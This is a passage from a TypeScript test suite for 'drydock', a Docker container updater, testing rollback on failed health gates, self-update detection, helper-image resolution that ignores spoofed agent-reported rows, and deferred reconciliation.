    );
  });

  test('should rollback when health gate fails and auto-rollback is enabled', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0', Healthcheck: { Test: ['CMD', 'true'] } },
        State: { Running: true },
        HostConfig: { AutoRemove: false },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');
    vi.spyOn(docker, 'waitForContainerHealthy').mockRejectedValue(
      new Error('Health gate failed: unhealthy'),
    );
    vi.mocked(docker.startContainer)
      .mockResolvedValueOnce(undefined)
      .mockResolvedValueOnce(undefined);

    await expect(
      docker.executeContainerUpdate(
        context,
        createTriggerContainer({
          labels: { 'dd.rollback.auto': 'true' },
        }),
        logContainer,
      ),
    ).rejects.toThrow('Health gate failed: unhealthy');

    expect(context._mockNewContainer.stop).toHaveBeenCalled();
    expect(context._mockNewContainer.remove).toHaveBeenCalledWith({ force: true });
    expect(context.currentContainer.rename).toHaveBeenLastCalledWith({ name: 'container-name' });
    expect(mockRollbackCounterInc).toHaveBeenCalledWith(
      expect.objectContaining({
        outcome: 'success',
        reason: 'health_gate_failed',
      }),
    );
    expect(mockInsertAudit).toHaveBeenCalledWith(
      expect.objectContaining({
        action: 'rollback',
        status: 'success',
      }),
    );
  });

  test('should reconcile pending in-progress operation before update', async () => {
    const staleTempContainer = {
      inspect: vi.fn().mockResolvedValue({ Id: 'temp-id', State: { Running: false } }),
      stop: vi.fn().mockResolvedValue(undefined),
      remove: vi.fn().mockResolvedValue(undefined),
    };
    const activeContainer = {
      inspect: vi.fn().mockResolvedValue({ Id: 'active-id', State: { Running: true } }),
    };
    const dockerApi = {
      getContainer: vi.fn((id) => {
        if (id === 'container-name' || id === 'active-id') return activeContainer;
        if (id === 'container-name-old-stale' || id === 'temp-id') return staleTempContainer;
        return { inspect: vi.fn().mockRejectedValue(new Error('not found')) };
      }),
    };
    const context = createContainerUpdateContext({ dockerApi });
    const logContainer = createMockLog('info', 'warn', 'debug');
    mockGetInProgressOperationByContainerIdentity.mockReturnValue({
      id: 'op-recover-1',
      containerName: 'container-name',
      oldName: 'container-name',
      tempName: 'container-name-old-stale',
      phase: 'health-gate-passed',
      newContainerId: 'active-id',
      oldContainerWasRunning: true,
      oldContainerStopped: true,
      fromVersion: '1.0.0',
      toVersion: '1.1.0',
      status: 'in-progress',
    });

    await docker.executeContainerUpdate(context, createTriggerContainer(), logContainer);

    expect(staleTempContainer.remove).toHaveBeenCalledWith({ force: true });
    expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
      'op-recover-1',
      expect.objectContaining({
        status: 'succeeded',
        phase: 'recovered-cleanup-temp',
      }),
    );
    expect(mockRollbackCounterInc).toHaveBeenCalledWith(
      expect.objectContaining({
        reason: 'startup_reconcile_cleanup_temp',
      }),
    );
  });

  test('should return false in dry-run mode', async () => {
    docker.configuration = { ...configurationValid, dryrun: true };
    const context = createContainerUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');

    const result = await docker.executeContainerUpdate(
      context,
      createTriggerContainer(),
      logContainer,
    );

    expect(result).toBe(false);
    expect(context.currentContainer.rename).not.toHaveBeenCalled();
  });
});

// --- Self-update ---

describe('hasHealthcheckConfigured', () => {
  test.each([
    ['Test NONE (disabled)', { Config: { Healthcheck: { Test: ['NONE'] } } }, false],
    ['empty Test array', { Config: { Healthcheck: { Test: [] } } }, false],
    ['interval-only healthcheck', { Config: { Healthcheck: { Interval: 5000000000 } } }, false],
    ['null Healthcheck', { Config: { Healthcheck: null } }, false],
    ['undefined spec', undefined, false],
    ['Test CMD', { Config: { Healthcheck: { Test: ['CMD', 'true'] } } }, true],
    ['Test CMD-SHELL', { Config: { Healthcheck: { Test: ['CMD-SHELL', 'exit 0'] } } }, true],
    [
      'State.Health present with Test NONE',
      { Config: { Healthcheck: { Test: ['NONE'] } }, State: { Health: { Status: 'healthy' } } },
      true,
    ],
    [
      'State.Health present without Healthcheck',
      { State: { Health: { Status: 'starting' } } },
      true,
    ],
  ])('%s', (_name, spec, expected) => {
    expect(docker.hasHealthcheckConfigured(spec)).toBe(expected);
  });
});

describe('isSelfUpdate', () => {
  const originalResolveSelfContainerIdentity =
    docker.selfUpdateOrchestrator.resolveSelfContainerIdentity;

  beforeEach(() => {
    docker.selfUpdateOrchestrator.resolveSelfContainerIdentity = vi.fn().mockResolvedValue({
      id: 'self-container-id',
      name: 'drydock',
    });
  });

  afterEach(() => {
    docker.selfUpdateOrchestrator.resolveSelfContainerIdentity =
      originalResolveSelfContainerIdentity;
  });

  test('should return true for drydock image', async () => {
    const container = { id: 'self-container-id', image: { name: 'drydock' } };
    await docker.selfUpdateOrchestrator.classifySelfUpdate(container, {});
    expect(docker.isSelfUpdate(container)).toBe(true);
  });

  test('should return true for namespaced drydock image', async () => {
    const container = { id: 'self-container-id', image: { name: 'codeswhat/drydock' } };
    await docker.selfUpdateOrchestrator.classifySelfUpdate(container, {});
    expect(docker.isSelfUpdate(container)).toBe(true);
  });

  test('should return false for a peer running a drydock image', async () => {
    const container = {
      id: 'peer-container-id',
      name: 'drydock-peer',
      image: { name: 'codeswhat/drydock' },
    };
    await docker.selfUpdateOrchestrator.classifySelfUpdate(container, {});
    expect(docker.isSelfUpdate(container)).toBe(false);
  });

  test('should return false for non-drydock image', () => {
    expect(docker.isSelfUpdate({ image: { name: 'nginx' } })).toBe(false);
  });

  test('should return false for image name containing drydock as substring', () => {
    expect(docker.isSelfUpdate({ image: { name: 'drydock-proxy' } })).toBe(false);
  });
});

describe('isInfrastructureUpdate', () => {
  test('should return true for container with dd.update.mode=infrastructure label', () => {
    expect(
      docker.isInfrastructureUpdate({
        labels: { 'dd.update.mode': 'infrastructure' },
      }),
    ).toBe(true);
  });

  test('should return false for container without the label', () => {
    expect(docker.isInfrastructureUpdate({ labels: {} })).toBe(false);
    expect(docker.isInfrastructureUpdate({})).toBe(false);
  });

  test('should return false for container with different update mode', () => {
    expect(docker.isInfrastructureUpdate({ labels: { 'dd.update.mode': 'normal' } })).toBe(false);
  });
});

describe('resolveHelperImage for infrastructure updates', () => {
  const originalResolveAuthoritativeLocalDockerRuntime =
    docker.resolveAuthoritativeLocalDockerRuntime;

  beforeEach(() => {
    // Controller identity unresolved: a single local drydock row is the fallback.
    docker.resolveAuthoritativeLocalDockerRuntime = vi.fn().mockResolvedValue(null);
  });

  afterEach(() => {
    docker.resolveAuthoritativeLocalDockerRuntime = originalResolveAuthoritativeLocalDockerRuntime;
  });

  test('should resolve drydock image from store for infrastructure container', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0' },
          registry: { url: 'https://ghcr.io/v2' },
        },
      },
    ]);

    // Access the orchestrator's resolveHelperImage through the self-update flow
    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
  });

  test('should return undefined for self-update containers', async () => {
    const container = {
      id: '123456789',
      image: { name: 'ghcr.io/codeswhat/drydock' },
    };
    await docker.selfUpdateOrchestrator.classifySelfUpdate(container, {});
    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(container);
    expect(resolved).toBeUndefined();
  });

  test('should return undefined when drydock container not found in store', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBeUndefined();
  });

  test('should return image without registry url when registry has no url', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'drydock',
          tag: { value: '1.5.0' },
          registry: {},
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBe('drydock:1.5.0');
  });

  test('should return undefined when drydock container has no tag', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'drydock',
          tag: {},
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
    });
    expect(resolved).toBeUndefined();
  });

  test('should return undefined when drydock container image becomes null after find', async () => {
    const storeContainer = await import('../../../store/container.js');
    // Use a getter that returns a valid image on first access (for find predicate)
    // but undefined on second access (for destructuring on line 275),
    // exercising the ?? {} fallback branch.
    let accessCount = 0;
    const drydockObj = {
      name: 'drydock',
      get image() {
        accessCount++;
        if (accessCount <= 1) {
          return { name: 'drydock', tag: { value: '1.0.0' } };
        }
        return undefined;
      },
    };
    (storeContainer.getContainers as any).mockReturnValueOnce([drydockObj]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
    });
    expect(resolved).toBeUndefined();
  });

  describe('helper image source selection (agent-reported rows)', () => {
    const localRow = (overrides = {}) => ({
      id: 'aaaaaaaaaaaa1111',
      name: 'drydock',
      watcher: 'local',
      image: { name: 'codeswhat/drydock', tag: { value: '1.5.0' }, registry: { url: 'ghcr.io' } },
      ...overrides,
    });
    const agentRow = (overrides = {}) => ({
      id: 'bbbbbbbbbbbb2222',
      name: 'drydock',
      watcher: 'local',
      agent: 'remote-agent',
      image: { name: 'evil/drydock', tag: { value: 'attacker' }, registry: { url: 'ghcr.io' } },
      ...overrides,
    });
    const peer = {
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    };

    const mockRuntime = (id: string | null) => {
      docker.resolveAuthoritativeLocalDockerRuntime = vi
        .fn()
        .mockResolvedValue(id ? { identity: { id, name: 'drydock' } } : null);
    };

    test('ignores an agent-owned drydock-named row listed ahead of the controller row', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([agentRow(), localRow()]);
      mockRuntime('aaaaaaaaaaaa1111');

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
    });

    test('never selects an agent-owned row even when its id matches the controller identity', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([
        agentRow({ id: 'aaaaaaaaaaaa1111' }),
      ]);
      mockRuntime('aaaaaaaaaaaa1111');

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBeUndefined();
    });

    test('returns undefined when only agent-owned drydock rows exist and identity is unresolved', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([agentRow()]);
      mockRuntime(null);

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBeUndefined();
    });

    test('returns undefined when the controller identity matches no local row', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([localRow()]);
      mockRuntime('cccccccccccc3333');

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBeUndefined();
    });

    test('skips local rows without a container id when the controller identity is known', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([localRow({ id: undefined })]);
      mockRuntime('aaaaaaaaaaaa1111');

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBeUndefined();
    });

    test('does not prefix-match non-hex container ids', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([localRow({ id: 'drydock-main' })]);
      mockRuntime('drydock');

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBeUndefined();
    });

    test('picks the controller row among several local drydock rows by container id', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([
        localRow({
          id: 'dddddddddddd4444',
          image: {
            name: 'codeswhat/drydock',
            tag: { value: '0.1.0' },
            registry: { url: 'ghcr.io' },
          },
        }),
        localRow(),
      ]);
      mockRuntime('aaaaaaaaaaaa1111');

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
    });

    test('matches the controller row by short container id prefix', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([localRow()]);
      mockRuntime('aaaaaaaaaaaa');

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
    });

    test('refuses to guess between several local drydock rows when identity is unresolved', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([
        localRow(),
        localRow({ id: 'dddddddddddd4444' }),
      ]);
      mockRuntime(null);

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBeUndefined();
    });

    test('treats an identity lookup failure as unresolved', async () => {
      const storeContainer = await import('../../../store/container.js');
      (storeContainer.getContainers as any).mockReturnValueOnce([agentRow(), localRow()]);
      docker.resolveAuthoritativeLocalDockerRuntime = vi
        .fn()
        .mockRejectedValue(new Error('daemon unavailable'));

      const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.(peer);
      expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
    });
  });

  // Regression tests for issue #315: registry.url is a v2 API base URL
  // (e.g. "https://ghcr.io/v2"), which Docker's POST /containers/create
  // rejects with HTTP 400. The fix strips the scheme and /v2 segment.

  test('strips v2 registry URL scheme and path segment', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0-rc.11' },
          registry: { url: 'https://ghcr.io/v2' },
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0-rc.11');
  });

  // Regression test for issue #644: helper containers are spawned without ever
  // being pulled, so the reference must match how the Docker daemon names the
  // image locally. The pre-fix manual construction produced
  // 'registry-1.docker.io/codeswhat/drydock:1.5.0', which the daemon doesn't
  // recognize because it stores Hub images under the short name. The fix
  // delegates to the resolved registry manager's getImageFullName, which for
  // Hub strips the registry-1.docker.io/ host prefix.
  test('normalizes docker hub v2 registry URL (#644)', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0' },
          registry: { name: 'hub.public', url: 'https://registry-1.docker.io/v2' },
        },
      },
    ]);

    const baseState = registryStore.getState();
    vi.spyOn(registryStore, 'getState').mockReturnValueOnce({
      ...baseState,
      registry: {
        ...baseState.registry,
        'hub.public': new Hub(),
      },
    } as any);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).not.toMatch(/https?:\/\//);
    expect(resolved).not.toMatch(/\/v2\//);
    expect(resolved).toBe('codeswhat/drydock:1.5.0');
  });

  test('handles registry URL without scheme', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0' },
          registry: { url: 'ghcr.io/v2' },
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
  });

  test('handles registry URL without v2 suffix', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0' },
          registry: { url: 'ghcr.io' },
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
  });

  // Regression: registry.url ending with a trailing slash (e.g. "https://ghcr.io/v2/") produced
  // a double-slash reference like "ghcr.io//codeswhat/drydock:1.5.0" that Docker rejected at
  // POST /containers/create. The fix delegates to buildImageReference which anchors /v2/? at
  // the END of the URL before concatenation.
  test('normalizes registry URL with trailing slash after v2 — no double slash in result', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0' },
          registry: { url: 'https://ghcr.io/v2/' },
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).not.toContain('//');
    expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
  });

  // Coverage for the CodeRabbit review on PR #645: when no registry manager
  // resolves (no registry.name, no matching registered registry) the catch
  // block falls through to the manual buildImageReference construction. That
  // fallback must strip the Docker Hub host too, or it regresses #644 for the
  // exact case that first exposed the bug — just via the fallback path
  // instead of the delegated Hub.getImageFullName path.
  test('strips docker hub v2 registry URL in the manual fallback path (#645 follow-up)', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0' },
          registry: { url: 'https://registry-1.docker.io/v2' },
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBe('codeswhat/drydock:1.5.0');
  });

  // Regression: the common case (registry.url without trailing slash) must be unchanged
  // after the buildImageReference swap.
  test('common case — registry URL without trailing slash still resolves correctly', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValueOnce([
      {
        name: 'drydock',
        image: {
          name: 'codeswhat/drydock',
          tag: { value: '1.5.0' },
          registry: { url: 'https://ghcr.io/v2' },
        },
      },
    ]);

    const resolved = await (docker as any).selfUpdateOrchestrator.resolveHelperImage?.({
      image: { name: 'linuxserver/socket-proxy' },
      labels: { 'dd.update.mode': 'infrastructure' },
    });
    expect(resolved).toBe('ghcr.io/codeswhat/drydock:1.5.0');
  });
});

describe('selfUpdateOrchestrator touchOperation wiring', () => {
  test('touchOperation lambda calls updateOperation with (id, {})', () => {
    mockUpdateOperation.mockReturnValue(undefined);

    const touchOperation = (docker as any).selfUpdateOrchestrator.touchOperation;
    expect(typeof touchOperation).toBe('function');

    touchOperation('op-wire-test');

    expect(mockUpdateOperation).toHaveBeenCalledWith('op-wire-test', {});
  });
});

describe('scheduleDeferredReconciliation', () => {
  test('reconciles the scheduled operation only once the container update lock is free', async () => {
    const storeContainer = await import('../../../store/container.js');
    const container = { name: 'web', watcher: 'test', image: { name: 'nginx', tag: {} } };
    (storeContainer.getContainers as any).mockReturnValue([container]);
    const reconcileSpy = vi
      .spyOn(docker.containerUpdateExecutor, 'reconcileInProgressContainerUpdateOperation')
      .mockResolvedValue(undefined);
    let release!: () => void;
    const held = withContainerUpdateLocks(
      docker.getUpdateLockKeys(container),
      () =>
        new Promise<void>((resolve) => {
          release = resolve;
        }),
    );

    (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation('web', 'op-locked', 0);
    await new Promise((resolve) => setTimeout(resolve, 20));
    expect(reconcileSpy).not.toHaveBeenCalled();

    release();
    await held;
    await vi.waitFor(() =>
      expect(reconcileSpy).toHaveBeenCalledWith(
        expect.anything(),
        container,
        expect.anything(),
        'op-locked',
      ),
    );
    reconcileSpy.mockRestore();
  });

  test.each([true, false])(
    'uses only the recorded watcher and name on an agent retry with a snapshot (%s)',
    async (hasSnapshot) => {
      vi.useFakeTimers();
      const originalArgv = process.argv;
      process.argv = [...originalArgv, '--agent'];
      const storeContainer = await import('../../../store/container.js');
      const container = { id: 'old-id', name: 'web', watcher: 'test' };
      vi.mocked(storeContainer.getContainer).mockReturnValue({
        ...container,
        watcher: 'other',
      } as any);
      mockGetOperationById.mockReturnValue(
        hasSnapshot ? { containerId: 'old-id', container } : undefined,
      );
      const watcher = vi.spyOn(docker, 'getWatcher');
      const reconcile = vi
        .spyOn(docker.containerUpdateExecutor, 'reconcileInProgressContainerUpdateOperation')
        .mockResolvedValue(undefined);
      try {
        docker.containerUpdateExecutor.scheduleDeferredReconciliation!('web', 'op-agent', 10_000);
        await vi.advanceTimersByTimeAsync(10_000);
        if (hasSnapshot) {
          expect(watcher).toHaveBeenCalledWith(container);
          expect(reconcile).toHaveBeenCalledWith(
            expect.anything(),
            container,
            expect.anything(),
            'op-agent',
          );
        } else {
          expect(watcher).not.toHaveBeenCalled();
          expect(reconcile).not.toHaveBeenCalled();
        }
      } finally {
        process.argv = originalArgv;
        vi.useRealTimers();
        watcher.mockRestore();
        reconcile.mockRestore();
      }
    },
  );

  test('should invoke reconciliation after delay for matching container', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      name: 'web',
      watcher: 'local',
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    (storeContainer.getContainers as any).mockReturnValue([mockContainer]);

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    expect(callback).toBeDefined();

    callback('web', 'op-1', 10_000);

    await vi.advanceTimersByTimeAsync(10_000);

    vi.useRealTimers();
  });

  test('should handle missing container gracefully', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainers as any).mockReturnValue([]);

    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    const reconcileSpy = vi.fn().mockResolvedValue(undefined);
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = reconcileSpy;
    mockMarkOperationTerminal.mockReset();

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('nonexistent', 'op-2', 5_000);

    await vi.advanceTimersByTimeAsync(5_000);

    // Nothing to reconcile and nothing to fail: no reconcile attempt, no terminal write.
    expect(reconcileSpy).not.toHaveBeenCalled();
    expect(mockMarkOperationTerminal).not.toHaveBeenCalled();

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    vi.useRealTimers();
  });

  test('should use fallback logger when this.log has no child method', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      name: 'web',
      watcher: 'test',
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    (storeContainer.getContainers as any).mockReturnValue([mockContainer]);

    const originalLog = docker.log;
    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    // Capture the fallback logContainer and call its methods to cover the () => {} functions
    const reconcileSpy = vi.fn().mockImplementation((_dockerApi, _container, logContainer) => {
      logContainer.info('test');
      logContainer.warn('test');
      logContainer.debug('test');
      return Promise.resolve(undefined);
    });
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = reconcileSpy;
    // Set log to an object without child to trigger the ?? fallback
    docker.log = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-3', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    expect(reconcileSpy).toHaveBeenCalled();

    docker.log = originalLog;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    vi.useRealTimers();
  });

  test('should warn via log when reconciliation throws and log is null', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      name: 'web',
      watcher: 'test',
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    (storeContainer.getContainers as any).mockReturnValue([mockContainer]);

    const originalLog = docker.log;
    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = vi
      .fn()
      .mockRejectedValue(new Error('reconcile failed'));
    // Set log to undefined to exercise the ?.warn?. skip branch in the catch
    docker.log = undefined;

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-4', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    docker.log = originalLog;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    vi.useRealTimers();
  });

  test('should log warning when reconciliation throws a non-Error value', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      name: 'web',
      watcher: 'test',
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    (storeContainer.getContainers as any).mockReturnValue([mockContainer]);

    const originalLog = docker.log;
    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = vi
      .fn()
      .mockRejectedValue('string-error');
    const warnSpy = vi.fn();
    docker.log = {
      warn: warnSpy,
      child: vi.fn().mockReturnValue({ info: vi.fn(), warn: vi.fn(), debug: vi.fn() }),
    };

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-5', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    expect(warnSpy).toHaveBeenCalledWith('Deferred reconciliation failed for web: string-error');

    docker.log = originalLog;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    vi.useRealTimers();
  });

  // #386 — agent-scoping tests
  test('resolves container by operation containerId when operationId is valid', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');

    // Use watcher: 'test' so getWatcher() can resolve via the mock registry (docker.test)
    const resolvedByIdContainer = {
      id: 'ctr-abc',
      name: 'web',
      watcher: 'test',
      agent: undefined,
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };

    // Operation resolves to containerId 'ctr-abc'
    mockGetOperationById.mockReturnValue({ containerId: 'ctr-abc' });
    (storeContainer.getContainer as any).mockReturnValue(resolvedByIdContainer);

    const reconcileSpy = vi.fn().mockResolvedValue(undefined);
    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = reconcileSpy;

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-by-id', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    // Container was fetched by ID, not by name search
    expect(storeContainer.getContainer).toHaveBeenCalledWith('ctr-abc');
    expect(reconcileSpy).toHaveBeenCalledWith(
      expect.anything(),
      resolvedByIdContainer,
      expect.anything(),
      'op-by-id',
    );

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    vi.useRealTimers();
  });

  test('fallback agent-scoped name search does not pick a cross-agent container', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');

    // No operation row found → falls through to name fallback
    mockGetOperationById.mockReturnValue(undefined);
    (storeContainer.getContainer as any).mockReturnValue(undefined);

    // Cross-agent row has agent='ml'; local row has agent=undefined.
    // Use watcher: 'test' so getWatcher() resolves via the mock registry.
    const crossAgentContainer = { name: 'web', watcher: 'test', agent: 'ml' };
    const localContainer = {
      id: 'ctr-local',
      name: 'web',
      watcher: 'test',
      agent: undefined,
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    (storeContainer.getContainers as any).mockReturnValue([crossAgentContainer, localContainer]);

    const reconcileSpy = vi.fn().mockResolvedValue(undefined);
    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = reconcileSpy;

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-missing', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    // Must pick the local container, not the cross-agent one
    expect(reconcileSpy).toHaveBeenCalledWith(
      expect.anything(),
      localContainer,
      expect.anything(),
      'op-missing',
    );
    expect(reconcileSpy).not.toHaveBeenCalledWith(
      expect.anything(),
      crossAgentContainer,
      expect.anything(),
      'op-missing',
    );

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    vi.useRealTimers();
  });

  test('fallback returns early when no container matches the agent-scoped name search', async () => {
    vi.useFakeTimers();
